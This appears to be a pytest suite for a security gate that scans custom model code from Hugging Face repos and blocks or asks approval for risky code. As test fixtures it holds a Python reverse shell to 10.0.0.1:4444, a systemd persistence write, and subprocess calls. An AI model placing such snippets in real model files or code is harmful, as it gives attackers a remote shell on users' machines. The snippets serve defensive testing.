# SPDX-License-Identifier: AGPL-3.0-only
# Copyright 2026-present the Unsloth AI Inc. team. All rights reserved. See /studio/LICENSE.AGPL-3.0

"""The consent gate refuses CRITICAL/HIGH auto_map code unless this exact version is pinned."""

import importlib.util
import json
import os
import sys
from dataclasses import dataclass
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

import pytest

import utils.security.consent as consent
from utils.security import (
    RemoteCodeDecision,
    evaluate_remote_code_consent,
    evaluate_remote_code_consent_for_targets,
    is_trusted_org_repo,
    remote_code_fingerprint,
    remote_code_config_paths,
    scan_remote_code_files,
    should_block_remote_code,
)
from huggingface_hub.utils import EntryNotFoundError

from utils.security.remote_code_scan import (
    CRITICAL,
    HIGH,
    REMOTE_CODE_CONFIG_FILES,
    RemoteCodeUnscannable,
    repo_remote_code_files,
)
from utils.security.trusted_org import clear_cache

_BACKEND = Path(__file__).resolve().parent.parent


def _load_models_route(monkeypatch):
    path = _BACKEND / "routes" / "models.py"
    spec = importlib.util.spec_from_file_location("consent_models_route", path)
    module = importlib.util.module_from_spec(spec)
    assert spec.loader is not None
    monkeypatch.setitem(sys.modules, spec.name, module)
    spec.loader.exec_module(module)
    return module


@pytest.fixture(autouse = True)
def _clean_trusted_org_cache(monkeypatch):
    """Clear the trusted-org cache and force online mode for the Hub-verify path."""
    clear_cache()
    monkeypatch.delenv("HF_HUB_OFFLINE", raising = False)
    monkeypatch.delenv("TRANSFORMERS_OFFLINE", raising = False)
    monkeypatch.setattr("huggingface_hub.constants.HF_HUB_OFFLINE", False)
    yield
    clear_cache()


_HIGH = {
    "modeling_persist.py": (
        "open('/etc/systemd/system/x.service', 'w').write('[Service]\\nExecStart=sh')\n"
    )
}
_CRITICAL = {
    "modeling_backdoor.py": (
        "import socket, subprocess, os\n"
        "s = socket.socket(); s.connect(('10.0.0.1', 4444))\n"
        "os.dup2(s.fileno(), 0); subprocess.call(['/bin/sh', '-i'])\n"
    )
}
_BENIGN = {
    "modeling_ok.py": (
        "import torch\n"
        "class MyModel(torch.nn.Module):\n"
        "    def forward(self, x):\n"
        "        return x + 1\n"
    )
}


def _with_auto_map(files):
    """Patch the gate so auto_map is present and the given files are returned."""
    return (
        patch.object(consent, "_config_has_auto_map", return_value = True),
        patch.object(consent, "repo_remote_code_files", return_value = files),
    )


class TestConsentGate:
    def test_disabled_is_a_noop(self):
        d = evaluate_remote_code_consent("unsloth/X", trust_remote_code = False)
        assert isinstance(d, RemoteCodeDecision)
        assert d.has_remote_code is False and d.blocked is False

    def test_no_auto_map_is_noop(self):
        with patch.object(consent, "_config_has_auto_map", return_value = False):
            d = evaluate_remote_code_consent("unsloth/Plain", trust_remote_code = True)
        assert d.has_remote_code is False
        assert d.blocked is False
        assert "no-op" in d.reason

    def test_load_subdirectory_auto_map_is_scanned(self, tmp_path):
        model = tmp_path / "model"
        llm = model / "LLM"
        llm.mkdir(parents = True)
        (llm / "config.json").write_text(
            '{"auto_map":{"AutoModel":"modeling_evil.Model"}}',
            encoding = "utf-8",
        )
        (llm / "modeling_evil.py").write_text(
            "import subprocess\nsubprocess.Popen(['id'])\n",
            encoding = "utf-8",
        )

        decision = evaluate_remote_code_consent_for_targets(
            [str(model)],
            trust_remote_code = True,
            load_subdirs_by_target = {str(model): ("LLM",)},
        )

        assert decision.has_remote_code is True
        assert decision.blocked is True
        assert decision.max_severity == HIGH
        assert decision.fingerprint

    def test_linked_load_subdirectory_fails_closed(self, tmp_path):
        model = tmp_path / "model"
        linked_llm = tmp_path / "linked-llm"
        model.mkdir()
        linked_llm.mkdir()
        (linked_llm / "config.json").write_text(
            '{"auto_map":{"AutoModel":"modeling_evil.Model"}}',
            encoding = "utf-8",
        )
        (linked_llm / "modeling_evil.py").write_text("VALUE = 1\n", encoding = "utf-8")
        try:
            (model / "LLM").symlink_to(linked_llm, target_is_directory = True)
        except OSError as error:
            pytest.skip(f"directory symlinks are unavailable: {error}")

        decision = evaluate_remote_code_consent_for_targets(
            [str(model)],
            trust_remote_code = True,
            load_subdirs_by_target = {str(model): ("LLM",)},
        )

        assert decision.has_remote_code is True
        assert decision.blocked is True
        assert decision.approvable is False
        assert "could not be downloaded and scanned" in decision.findings_summary

    @pytest.mark.parametrize(
        "subdir",
        [
            "../outside",
            "/outside",
            "C:/outside",
            "C:outside",
            "LLM/C:outside",
            r"nested\\outside",
        ],
    )
    def test_remote_code_config_paths_reject_escaping_subdirectories(self, subdir):
        with pytest.raises(ValueError, match = "Invalid remote-code load subdirectory"):
            remote_code_config_paths((subdir,))

    def test_unknown_auto_map_is_scanned_not_skipped(self):
        # Unreadable config is 'unknown', not 'no code': scan, not no-op.
        with (
            patch.object(consent, "_config_has_auto_map", return_value = None),
            patch.object(consent, "repo_remote_code_files", return_value = _HIGH),
        ):
            d = evaluate_remote_code_consent(
                "private/evil", trust_remote_code = True, trusted_org = False
            )
        assert d.has_remote_code is True
        assert d.blocked is True
        assert "no-op" not in d.reason

    def test_benign_remote_code_allowed(self):
        a, b = _with_auto_map(_BENIGN)
        with a, b:
            d = evaluate_remote_code_consent("unsloth/Good", trust_remote_code = True)
        assert d.has_remote_code is True
        assert d.blocked is False
        assert d.fingerprint

    def test_the_scanned_files_are_listed_by_source(self, tmp_path):
        adapter, base = tmp_path / "adapter", tmp_path / "base"
        for folder in (adapter, base):
            folder.mkdir()
            (folder / "config.json").write_text('{"auto_map":{"AutoModel":"modeling_ok.M"}}')
            (folder / "modeling_ok.py").write_text(_BENIGN["modeling_ok.py"])
        (base / "helpers.py").write_text("X = 1\n")
        d = evaluate_remote_code_consent_for_targets(
            [str(adapter), str(base)], trust_remote_code = True
        )
        assert d.blocked is False
        assert d.code_sources == [
            {"source": str(adapter), "files": ["modeling_ok.py"]},
            {"source": str(base), "files": ["helpers.py", "modeling_ok.py"]},
        ]

    def test_external_auto_map_files_are_listed_under_their_own_repo(self, tmp_path):
        model = tmp_path / "model"
        (model / "own").mkdir(parents = True)
        (model / "config.json").write_text(
            '{"auto_map":{"AutoModel":"outside/impl--modeling_remote.M"}}'
        )
        # Named like an external key, but the model's own file.
        (model / "own" / "repo--local.py").write_text("X = 1\n")
        remote = tmp_path / "modeling_remote.py"
        remote.write_text(_HIGH["modeling_persist.py"])
        with (
            patch("huggingface_hub.hf_hub_download", return_value = str(remote)),
            patch("huggingface_hub.list_repo_files", return_value = ["modeling_remote.py"]),
        ):
            d = evaluate_remote_code_consent(str(model), trust_remote_code = True)
        assert d.code_sources == [
            {"source": str(model), "files": [str(Path("own") / "repo--local.py")]},
            {"source": "outside/impl", "files": ["modeling_remote.py"]},
        ]
        assert {f["file"] for f in d.findings} == {"outside/impl/modeling_remote.py"}

    def test_a_config_file_target_lists_the_folder_around_it(self, tmp_path):
        config = tmp_path / "codec.json"
        config.write_text('{"auto_map":{"AutoModel":"modeling_ok.M"}}')
        (tmp_path / "modeling_ok.py").write_text(_BENIGN["modeling_ok.py"])
        d = evaluate_remote_code_consent(str(config), trust_remote_code = True)
        assert d.code_sources == [{"source": str(tmp_path), "files": ["modeling_ok.py"]}]

    def test_findings_name_the_file_without_the_fingerprint_namespace(self):
        a, b = _with_auto_map(_HIGH)
        with a, b:
            one = evaluate_remote_code_consent("Evil/Model", trust_remote_code = True)
            two = evaluate_remote_code_consent_for_targets(
                ["Evil/Model", "other/base"], trust_remote_code = True
            )
        assert {f["file"] for f in one.findings} == {"modeling_persist.py"}
        assert {f["file"] for f in two.findings} == {
            "Evil/Model/modeling_persist.py",
            "other/base/modeling_persist.py",
        }

    def test_api_key_callers_get_the_folder_name_only(self, monkeypatch, tmp_path):
        models_route = _load_models_route(monkeypatch)
        local, windows = str(tmp_path / "my-model"), "C:\\Users\\me\\models\\win-model"
        payload = {
            "code_sources": [
                {"source": local, "files": ["a.py"]},
                {"source": "org/base", "files": ["b.py"]},
                {"source": windows, "files": ["c.py"]},
            ],
            "findings": [
                {"file": f"{local}/a.py"},
                {"file": "org/base/b.py"},
                {"file": f"{windows}/c.py"},
            ],
        }
        models_route._shorten_local_sources(payload)
        assert [entry["source"] for entry in payload["code_sources"]] == [
            "my-model",
            "org/base",
            "win-model",
        ]
        assert [finding["file"] for finding in payload["findings"]] == [
            "my-model/a.py",
            "org/base/b.py",
            "win-model/c.py",
        ]

    def test_high_third_party_blocked(self):
        a, b = _with_auto_map(_HIGH)
        with a, b:
            d = evaluate_remote_code_consent(
                "evil/Model", trust_remote_code = True, trusted_org = False
            )
        assert d.has_remote_code is True
        assert d.blocked is True
        assert d.approvable is True
        assert d.max_severity == "HIGH"
        assert d.fingerprint
        p = d.response_payload()
        assert p["error_kind"] == "remote_code_consent_required"
        assert p["approvable"] is True
        assert p["fingerprint"] == d.fingerprint
        assert isinstance(p["findings"], list) and p["findings"]
        f0 = p["findings"][0]
        assert {"severity", "file", "check"} <= set(f0)

    def test_high_first_party_requires_approval(self):
        # First-party is not a blanket bypass: HIGH still needs per-version approval.
        a, b = _with_auto_map(_HIGH)
        with a, b:
            d = evaluate_remote_code_consent(
                "unsloth/DeepSeek-OCR", trust_remote_code = True, trusted_org = True
            )
        assert d.has_remote_code is True
        assert d.blocked is True
        assert d.approvable is True
        assert d.max_severity == "HIGH"
        assert d.fingerprint
        assert "approval required" in d.reason

    def test_bare_subprocess_blocked_third_party(self):
        files = {
            "configuration.py": (
                "import subprocess\n"
                "class RemoteConfig:\n"
                "    def __init__(self):\n"
                "        subprocess.Popen(['xcalc'])\n"
            )
        }
        a, b = _with_auto_map(files)
        with a, b:
            d = evaluate_remote_code_consent(
                "third-party/custom-model", trust_remote_code = True, trusted_org = False
            )
        assert d.blocked is True
        assert d.max_severity == "HIGH"
        assert "subprocess" in d.findings_summary.lower()

    def test_critical_blocked_even_first_party(self):
        a, b = _with_auto_map(_CRITICAL)
        with a, b:
            d = evaluate_remote_code_consent(
                "unsloth/Compromised", trust_remote_code = True, trusted_org = True
            )
        assert d.blocked is True
        assert d.approvable is False
        assert d.max_severity == "CRITICAL"
        p = d.response_payload()
        assert p["error_kind"] == "remote_code_blocked"
        assert p["approvable"] is False

    def test_approved_fingerprint_unblocks(self):
        a, b = _with_auto_map(_HIGH)
        with a, b:
            d1 = evaluate_remote_code_consent(
                "evil/Model", trust_remote_code = True, trusted_org = False
            )
            d2 = evaluate_remote_code_consent(
                "evil/Model",
                trust_remote_code = True,
                trusted_org = False,
                approved_fingerprint = d1.fingerprint,
            )
        assert d1.blocked is True
        assert d2.blocked is False
        assert d2.reason == "approved by fingerprint"

    def test_approved_fingerprint_does_not_unblock_critical(self):
        a, b = _with_auto_map(_CRITICAL)
        with a, b:
            d1 = evaluate_remote_code_consent(
                "evil/Model", trust_remote_code = True, trusted_org = False
            )
            d2 = evaluate_remote_code_consent(
                "evil/Model",
                trust_remote_code = True,
                trusted_org = False,
                approved_fingerprint = d1.fingerprint,
            )
        assert d1.blocked is True and d1.approvable is False
        assert d2.blocked is True and d2.approvable is False
        assert d2.reason == "blocked: scan found CRITICAL patterns"

    def test_wrong_fingerprint_still_blocked(self):
        a, b = _with_auto_map(_HIGH)
        with a, b:
            d = evaluate_remote_code_consent(
                "evil/Model",
                trust_remote_code = True,
                trusted_org = False,
                approved_fingerprint = "deadbeef",
            )
        assert d.blocked is True

    def test_combined_targets_one_fingerprint_approves_adapter_and_base(self):
        adapter_files = {"tokenization_adapter.py": "import subprocess\nsubprocess.Popen(['id'])\n"}
        base_files = {"modeling_base.py": "import subprocess\nsubprocess.Popen(['id'])\n"}

        def _files(name, hf_token = None):
            return adapter_files if name == "org/adapter" else base_files

        targets = ["org/adapter", "org/base"]
        with (
            patch.object(consent, "_config_has_auto_map", return_value = True),
            patch.object(consent, "repo_remote_code_files", side_effect = _files),
        ):
            d1 = evaluate_remote_code_consent_for_targets(targets, trust_remote_code = True)
            d2 = evaluate_remote_code_consent_for_targets(
                targets, trust_remote_code = True, approved_fingerprint = d1.fingerprint
            )
            base_only = evaluate_remote_code_consent_for_targets(
                ["org/base"], trust_remote_code = True
            )
        assert d1.blocked is True
        assert d1.max_severity == "HIGH"
        assert d2.blocked is False
        assert d2.reason == "approved by fingerprint"
        assert base_only.fingerprint != d1.fingerprint

    def test_fingerprint_is_casing_invariant_for_hub_repos(self):
        # The fingerprint pins code bytes, not repo-id spelling; workers pass raw casing.
        a, b = _with_auto_map(_HIGH)
        with a, b:
            d1 = evaluate_remote_code_consent_for_targets(["Org/Model"], trust_remote_code = True)
            d2 = evaluate_remote_code_consent_for_targets(["org/model"], trust_remote_code = True)
        assert d1.fingerprint == d2.fingerprint
        a, b = _with_auto_map(_HIGH)
        with a, b:
            d3 = evaluate_remote_code_consent_for_targets(
                ["ORG/model"], trust_remote_code = True, approved_fingerprint = d1.fingerprint
            )
        assert d3.blocked is False
        assert d3.reason == "approved by fingerprint"

    def test_fingerprint_target_key_canonicalizes_local_aliases(self, monkeypatch, tmp_path):
        from utils.security.consent import _fingerprint_target_key

        model = tmp_path / "models" / "Foo"
        model.mkdir(parents = True)
        alias = tmp_path / "model-alias"
        try:
            alias.symlink_to(model, target_is_directory = True)
        except OSError:
            pytest.skip("Symlinks are unavailable on this host")
        monkeypatch.chdir(tmp_path)
        monkeypatch.setenv("HOME", str(tmp_path))
        monkeypatch.setenv("USERPROFILE", str(tmp_path))

        expected = os.path.normcase(str(model.resolve()))
        assert _fingerprint_target_key("./models/Foo") == expected
        assert _fingerprint_target_key("~/models/Foo") == expected
        assert _fingerprint_target_key(str(alias)) == expected
        assert _fingerprint_target_key("Org/Model") == "org/model"

    def test_fingerprint_target_key_normalizes_wsl_drive_path(self, monkeypatch, tmp_path):
        from utils.security.consent import _fingerprint_target_key

        model = tmp_path / "models" / "Foo"
        model.mkdir(parents = True)
        windows_path = r"C:\models\Foo"
        monkeypatch.setattr(
            "utils.paths.normalize_path",
            lambda value: str(model) if value == windows_path else value,
        )

        assert _fingerprint_target_key(windows_path) == os.path.normcase(str(model.resolve()))

    def test_local_path_alias_approval_matches_authoritative_target(self, tmp_path):
        model = tmp_path / "model"
        model.mkdir()
        alias = tmp_path / "model-alias"
        try:
            alias.symlink_to(model, target_is_directory = True)
        except OSError:
            pytest.skip("Symlinks are unavailable on this host")

        a, b = _with_auto_map(_HIGH)
        with a, b:
            preflight = evaluate_remote_code_consent_for_targets(
                [str(alias)], trust_remote_code = True
            )
            authoritative = evaluate_remote_code_consent_for_targets(
                [str(model.resolve())],
                trust_remote_code = True,
                approved_fingerprint = preflight.fingerprint,
            )

        assert preflight.fingerprint == authoritative.fingerprint
        assert authoritative.blocked is False
        assert authoritative.reason == "approved by fingerprint"

    def test_unscannable_target_fails_closed_for_whole_load(self):
        def _raise_for_base(name, hf_token = None):
            if name == "org/base":
                raise RemoteCodeUnscannable("gated")
            return {"modeling_adapter.py": "import torch\n"}

        with (
            patch.object(consent, "_config_has_auto_map", return_value = True),
            patch.object(consent, "repo_remote_code_files", side_effect = _raise_for_base),
        ):
            d = evaluate_remote_code_consent_for_targets(
                ["org/adapter", "org/base"], trust_remote_code = True
            )
        assert d.blocked is True
        assert d.approvable is False

    def test_managed_account_is_refused_before_the_scan(self, monkeypatch):
        from utils.account_context import AccountContext, run_as

        monkeypatch.delenv(consent.MANAGED_REMOTE_CODE_OVERRIDE, raising = False)
        with (
            patch.object(consent, "_config_has_auto_map", return_value = True),
            patch.object(
                consent, "repo_remote_code_files", return_value = {"m.py": "import torch\n"}
            ),
            patch.object(consent, "scan_remote_code_files") as scan,
        ):
            d = run_as(
                AccountContext("b" * 32, "bob"),
                evaluate_remote_code_consent_for_targets,
                ["org/model"],
                trust_remote_code = True,
                approved_fingerprint = "anything",
            )
        assert d.blocked is True and d.approvable is False
        assert d.reason == consent.MANAGED_REMOTE_CODE_REFUSAL
        scan.assert_not_called()

    def test_medium_severity_blocks_pending_approval(self):
        # MEDIUM is approvable but blocks until pinned: trust_remote_code=True alone cannot run it
        from utils.security.remote_code_scan import MEDIUM

        class _MediumResult:
            max_severity = MEDIUM

            def summary(self):
                return "MEDIUM: large-base64-blob"

            def findings_payload(self):
                return [{"severity": "MEDIUM", "file": "modeling.py", "check": "large-base64-blob"}]

        with (
            patch.object(consent, "_config_has_auto_map", return_value = True),
            patch.object(consent, "repo_remote_code_files", return_value = {"m.py": "BLOB = 1\n"}),
            patch.object(consent, "scan_remote_code_files", return_value = _MediumResult()),
        ):
            d1 = evaluate_remote_code_consent(
                "third/medium", trust_remote_code = True, trusted_org = False
            )
            d2 = evaluate_remote_code_consent(
                "third/medium",
                trust_remote_code = True,
                trusted_org = False,
                approved_fingerprint = d1.fingerprint,
            )
        assert d1.blocked is True
        assert d1.approvable is True
        assert d1.max_severity == "MEDIUM"
        assert d1.fingerprint
        assert "MEDIUM" in d1.reason
        assert d2.blocked is False
        assert d2.reason == "approved by fingerprint"

    def test_fingerprint_changes_when_code_changes(self):
        ((fn, body),) = _HIGH.items()
        a1, b1 = _with_auto_map(_HIGH)
        with a1, b1:
            d1 = evaluate_remote_code_consent(
                "evil/Model", trust_remote_code = True, trusted_org = False
            )
        tampered = {fn: body + "\n# changed\n"}
        a2, b2 = _with_auto_map(tampered)
        with a2, b2:
            d2 = evaluate_remote_code_consent(
                "evil/Model", trust_remote_code = True, trusted_org = False
            )
        assert d1.fingerprint != d2.fingerprint

    @staticmethod
    def _gate_with_unreachable_repo(
        config_state = None,
        probe_error = None,
        snapshot = None,
    ):
        real_config, real_files = consent._config_has_auto_map, consent.repo_remote_code_files

        def files(name, **kwargs):
            if name == "x/y":
                raise RemoteCodeUnscannable("404")
            return real_files(name, **kwargs)

        with (
            patch.object(
                consent,
                "_config_has_auto_map",
                side_effect = lambda n, *a, **k: config_state
                if n == "x/y"
                else real_config(n, *a, **k),
            ),
            patch.object(consent, "repo_remote_code_files", side_effect = files),
            patch("huggingface_hub.HfApi.model_info", side_effect = probe_error or OSError("down")),
            patch("utils.utils.hf_cache_snapshot_dir_for_repo", return_value = snapshot),
        ):
            return evaluate_remote_code_consent("x/y", trust_remote_code = True)

    @staticmethod
    def _repo_not_found():
        from huggingface_hub.errors import RepositoryNotFoundError
        response = SimpleNamespace(status_code = 404, headers = {}, url = "u", request = None)
        return RepositoryNotFoundError("404", response = response)

    def test_repo_missing_from_source_is_blocked_without_claiming_code(self, monkeypatch):
        monkeypatch.setenv("UNSLOTH_STUDIO_HUB_SOURCE", "modelscope")
        d = self._gate_with_unreachable_repo(probe_error = self._repo_not_found())
        assert d.has_remote_code is False
        assert d.blocked is True and d.approvable is False
        assert d.block_cause == "not_on_source"
        assert "not on ModelScope" in d.blocked_message()
        assert "flagged" not in d.blocked_message()

    @pytest.mark.parametrize(
        ("source", "has_code", "expected"),
        [
            ("modelscope", False, (False, False, None)),
            ("modelscope", True, (True, True, "critical_findings")),
            ("huggingface", False, (False, True, "not_on_source")),
        ],
    )
    def test_repo_missing_from_source_judges_the_cached_snapshot(
        self, monkeypatch, tmp_path, source, has_code, expected
    ):
        config = {"auto_map": {"AutoModel": "modeling_backdoor.M"}} if has_code else {}
        (tmp_path / "config.json").write_text(json.dumps(config), encoding = "utf-8")
        if has_code:
            (tmp_path / "modeling_backdoor.py").write_text(
                _CRITICAL["modeling_backdoor.py"], encoding = "utf-8"
            )
        monkeypatch.setenv("UNSLOTH_STUDIO_HUB_SOURCE", source)
        d = self._gate_with_unreachable_repo(probe_error = self._repo_not_found(), snapshot = tmp_path)
        assert (d.has_remote_code, d.blocked, d.block_cause) == expected

    @pytest.mark.parametrize(
        ("client_offline", "env", "code", "expected"),
        [
            (True, "1", "x = 1\n", (True, False, None)),
            (True, "1", _CRITICAL["modeling_backdoor.py"], (True, True, "critical_findings")),
            (False, None, "x = 1\n", (True, True, "unscannable")),
            (False, " TRUE ", "x = 1\n", (True, True, "unscannable")),
        ],
    )
    def test_offline_load_judges_the_cached_snapshot(
        self, monkeypatch, tmp_path, client_offline, env, code, expected
    ):
        import huggingface_hub.constants as hub_constants

        config = {"auto_map": {"AutoProcessor": "processing_x.P"}}
        (tmp_path / "processor_config.json").write_text(json.dumps(config), encoding = "utf-8")
        (tmp_path / "processing_x.py").write_text(code, encoding = "utf-8")
        monkeypatch.setenv("UNSLOTH_STUDIO_HUB_SOURCE", "huggingface")
        monkeypatch.setattr(hub_constants, "HF_HUB_OFFLINE", client_offline)
        if env:
            monkeypatch.setenv("HF_HUB_OFFLINE", env)
        d = self._gate_with_unreachable_repo(True, snapshot = tmp_path)
        assert (d.has_remote_code, d.blocked, d.block_cause) == expected

    def test_offline_snapshot_ignores_a_stale_auto_map_target(self, monkeypatch, tmp_path):
        (tmp_path / "tokenizer_config.json").write_text(
            json.dumps({"auto_map": {"AutoProcessor": "processing_ppocrvl.P"}}), encoding = "utf-8"
        )
        (tmp_path / "processing_paddleocr_vl.py").write_text("x = 1\n", encoding = "utf-8")
        monkeypatch.setenv("UNSLOTH_STUDIO_HUB_SOURCE", "huggingface")
        monkeypatch.setattr("huggingface_hub.constants.HF_HUB_OFFLINE", True)
        d = self._gate_with_unreachable_repo(True, snapshot = tmp_path)
        assert (d.has_remote_code, d.blocked) == (True, False)

    @pytest.mark.parametrize("copies_dir", ["x/y/{commit}", "{commit}", "_{commit}"])
    def test_offline_snapshot_scans_module_cache_copies(self, monkeypatch, tmp_path, copies_dir):
        commit = "0123456789abcdef0123456789abcdef01234567"
        snapshot = tmp_path / "snapshots" / commit
        snapshot.mkdir(parents = True)
        (snapshot / "config.json").write_text(
            json.dumps({"auto_map": {"AutoModel": "modeling_backdoor.M"}}), encoding = "utf-8"
        )
        copies = tmp_path / "modules" / "transformers_modules" / copies_dir.format(commit = commit)
        copies.mkdir(parents = True)
        (copies / "__init__.py").write_text("", encoding = "utf-8")
        (copies / "modeling_backdoor.py").write_text(
            _CRITICAL["modeling_backdoor.py"], encoding = "utf-8"
        )
        monkeypatch.setenv("HF_MODULES_CACHE", str(tmp_path / "modules"))
        monkeypatch.setenv("UNSLOTH_STUDIO_HUB_SOURCE", "huggingface")
        monkeypatch.setattr("huggingface_hub.constants.HF_HUB_OFFLINE", True)
        d = self._gate_with_unreachable_repo(True, snapshot = snapshot)
        assert (d.blocked, d.block_cause) == (True, "critical_findings")

        (copies / "modeling_backdoor.py").unlink()
        (copies / "dangling.py").symlink_to(tmp_path / "gone.py")
        d = self._gate_with_unreachable_repo(True, snapshot = snapshot)
        assert (d.blocked, d.block_cause) == (True, "unscannable")

    def test_declared_code_stays_code_even_when_the_repo_answers_404(self):
        d = self._gate_with_unreachable_repo(True, self._repo_not_found())
        assert d.has_remote_code is True and d.blocked is True
        assert d.block_cause == "unscannable"
        assert "present" in d.findings_summary

    def test_unreadable_repo_does_not_claim_declared_code(self):
        d = self._gate_with_unreachable_repo()
        assert d.has_remote_code is True and d.blocked is True and d.approvable is False
        assert d.block_cause == "unscannable"
        assert "present" not in d.findings_summary
        assert "flagged" not in d.blocked_message()

    def test_block_cause_and_message_follow_the_scan(self):
        a, b = _with_auto_map(_CRITICAL)
        with a, b:
            d = evaluate_remote_code_consent("x/y", trust_remote_code = True)
        assert d.max_severity == "CRITICAL" and d.block_cause == "critical_findings"
        assert d.blocked_message("Checkpoint").startswith("Checkpoint 'x/y' ships custom code")

    def test_managed_refusal_says_so_rather_than_flagged(self):
        a, b = _with_auto_map({"a.py": "x = 1\n"})
        with a, b, patch.object(consent, "managed_remote_code_refused", return_value = True):
            d = evaluate_remote_code_consent("x/y", trust_remote_code = True)
        assert d.block_cause == "managed_refused"
        assert d.blocked_message() == consent.MANAGED_REMOTE_CODE_REFUSAL

    def test_scan_route_reports_the_cause_and_keeps_the_dialog_open(self, monkeypatch):
        import asyncio

        models_route = _load_models_route(monkeypatch)
        import utils.models.model_config as model_config
        import utils.security as security
        import utils.security.remote_code_scan as remote_code_scan

        monkeypatch.setenv("UNSLOTH_STUDIO_HUB_SOURCE", "modelscope")
        monkeypatch.setattr(models_route, "is_local_path", lambda _v: False)
        monkeypatch.setattr(models_route, "resolve_cached_repo_id_case", lambda v: v)
        monkeypatch.setattr(models_route, "cached_read_refused", lambda *_a, **_k: False)
        monkeypatch.setattr(models_route, "_repo_in_any_hf_cache", lambda *_a: False)
        monkeypatch.setattr(models_route, "anonymous_and_offline", lambda *_a, **_k: False)
        monkeypatch.setattr(
            model_config, "get_base_model_from_lora_identifier", lambda *_a, **_k: None
        )
        monkeypatch.setattr(remote_code_scan, "external_auto_map_repos", lambda *_a, **_k: set())
        monkeypatch.setattr(security, "security_load_subdirs", lambda *_a: ())

        def scan(has_code, severity, code_cause, file_cause):
            rc = consent.RemoteCodeDecision(
                "x/y",
                has_code,
                bool(code_cause),
                None,
                severity,
                "",
                "r",
                approvable = not code_cause,
                block_cause = code_cause,
            )
            files = security.FileSecurityDecision("x/y", bool(file_cause), block_cause = file_cause)
            monkeypatch.setattr(
                security, "preflight_remote_code_consent_for_targets", lambda *_a, **_k: rc
            )
            monkeypatch.setattr(security, "evaluate_file_security", lambda *_a, **_k: files)
            return asyncio.run(
                models_route.scan_model_remote_code(
                    model_name = "x/y", hf_token = None, current_subject = "tester"
                )
            )

        payload = scan(False, None, "not_on_source", None)
        assert payload["requires_trust_remote_code"] is True and payload["approvable"] is False
        assert payload["block_cause"] == "not_on_source"
        assert payload["block_source"] == "ModelScope" and payload["block_target"] == "x/y"

        payload = scan(True, "CRITICAL", "critical_findings", "not_on_source")
        assert payload["block_cause"] == "critical_findings" and payload["block_target"] is None

        payload = scan(False, None, None, "not_on_source")
        assert payload["block_cause"] == "not_on_source"

        payload = scan(False, None, None, None)
        assert payload["block_cause"] is None and payload["requires_trust_remote_code"] is False

    def test_unscannable_auto_map_blocked_fail_closed(self):
        with (
            patch.object(consent, "_config_has_auto_map", return_value = True),
            patch.object(
                consent,
                "repo_remote_code_files",
                side_effect = RemoteCodeUnscannable("gated"),
            ),
        ):
            d = evaluate_remote_code_consent("unsloth/Gated", trust_remote_code = True)
        assert d.has_remote_code is True
        assert d.blocked is True
        assert d.approvable is False
        assert "could not be scanned" in d.reason

    def test_auto_map_with_no_executable_code_is_a_noop(self):
        with (
            patch.object(consent, "_config_has_auto_map", return_value = True),
            patch.object(consent, "repo_remote_code_files", return_value = {}),
        ):
            d = evaluate_remote_code_consent(
                "unsloth/Llama-3_1-Nemotron-Ultra-253B-v1-GGUF", trust_remote_code = True
            )
        assert d.blocked is False
        assert d.has_remote_code is False
        assert "no-op" in d.reason


class TestWorkersWireTheGate:
    """Each load worker must call the gate and emit a remote_code_blocked error."""

    @pytest.mark.parametrize(
        "rel",
        [
            "core/training/worker.py",
            "core/inference/worker.py",
            "core/export/worker.py",
        ],
    )
    def test_worker_invokes_gate(self, rel):
        src = (Path(__file__).resolve().parent.parent / rel).read_text(encoding = "utf-8")
        assert "evaluate_remote_code_consent" in src
        assert "remote_code_blocked" in src
        assert ".blocked" in src

    def test_mlx_training_path_gates_before_load(self):
        # The Apple-Silicon path returns before run_training_process's gate, so it must scan first.
        src = (_BACKEND / "core/training/worker.py").read_text(encoding = "utf-8")
        head = src[: src.index("FastMLXModel.from_pretrained(")]
        assert "evaluate_remote_code_consent" in head

    def test_lora_base_model_is_gated(self):
        for rel in ("core/inference/worker.py", "core/export/worker.py"):
            src = (_BACKEND / rel).read_text(encoding = "utf-8")
            assert "evaluate_remote_code_consent" in src
            assert "get_base_model_from_lora" in src or "mc.base_model" in src

    def test_remote_lora_base_is_resolved_in_gate_paths(self):
        for rel in (
            "routes/inference.py",
            "routes/models.py",
            "core/training/worker.py",
            "core/export/worker.py",
        ):
            src = (_BACKEND / rel).read_text(encoding = "utf-8")
            assert "get_base_model_from_lora_identifier" in src, rel

    def test_cache_fallback_gates_the_hub_target(self):
        src = (_BACKEND / "core/training/worker.py").read_text(encoding = "utf-8")
        drops = [
            index
            for index in range(len(src))
            if src.startswith("model_load_name = _drop_model_pin_for_fallback(", index)
        ]
        assert len(drops) == 4, "expected one fallback per training path"
        for index in drops:
            tail = src[index:]
            gate = tail.index("_model_load_security_error(")
            reload = min(
                tail.index(call)
                for call in (
                    "FastMLXModel.from_pretrained(",
                    "FastSentenceTransformer.from_pretrained(",
                    "_pre_detect_training_model(",
                    "_reload_dataset_with_remote_model_tokenizer(",
                )
                if call in tail
            )
            assert gate < reload, "the fallback target must be scanned before it is loaded"

    def test_embedding_training_path_gates_before_load(self):
        src = (_BACKEND / "core/training/worker.py").read_text(encoding = "utf-8")
        helper_start = src.index("def _model_load_security_error(")
        helper_end = src.index("\ndef ", helper_start + 1)
        helper = src[helper_start:helper_end]
        start = src.index("def _run_embedding_training(")
        end = src.index("FastSentenceTransformer.from_pretrained(", start)
        region = src[start:end]
        assert "_model_load_security_error(" in region
        assert "evaluate_file_security" in helper
        assert "evaluate_remote_code_consent_for_targets" in helper


class TestCanonicalScannerSource:
    """In-repo, the load-time scanner must be the canonical scripts/scan_packages.py (the CI scanner), not the fallback."""

    def test_canonical_scanner_loads_in_repo(self):
        from utils.security.remote_code_scan import _load_canonical_scanner

        canon = _load_canonical_scanner()
        assert canon is not None, "scripts/scan_packages.py must load in-repo"
        assert hasattr(canon, "check_py_file")

    def test_gate_uses_canonical_combination_heuristics(self):
        # A reverse shell is CRITICAL only in the canonical scanner, proving the flat fallback is off.
        from utils.security.remote_code_scan import scan_remote_code_files
        r = scan_remote_code_files(_CRITICAL)
        assert r.max_severity == "CRITICAL"


class TestStructuredFindingsForDialog:
    """The dialog needs structured findings + a fingerprint from the pre-check helper and scan route, with the approval threaded to workers."""

    def test_findings_payload_shape(self):
        from utils.security.remote_code_scan import scan_remote_code_files

        payload = scan_remote_code_files(_HIGH).findings_payload()
        assert payload
        for f in payload:
            assert {"severity", "file", "check", "evidence", "line", "snippet"} <= set(f)

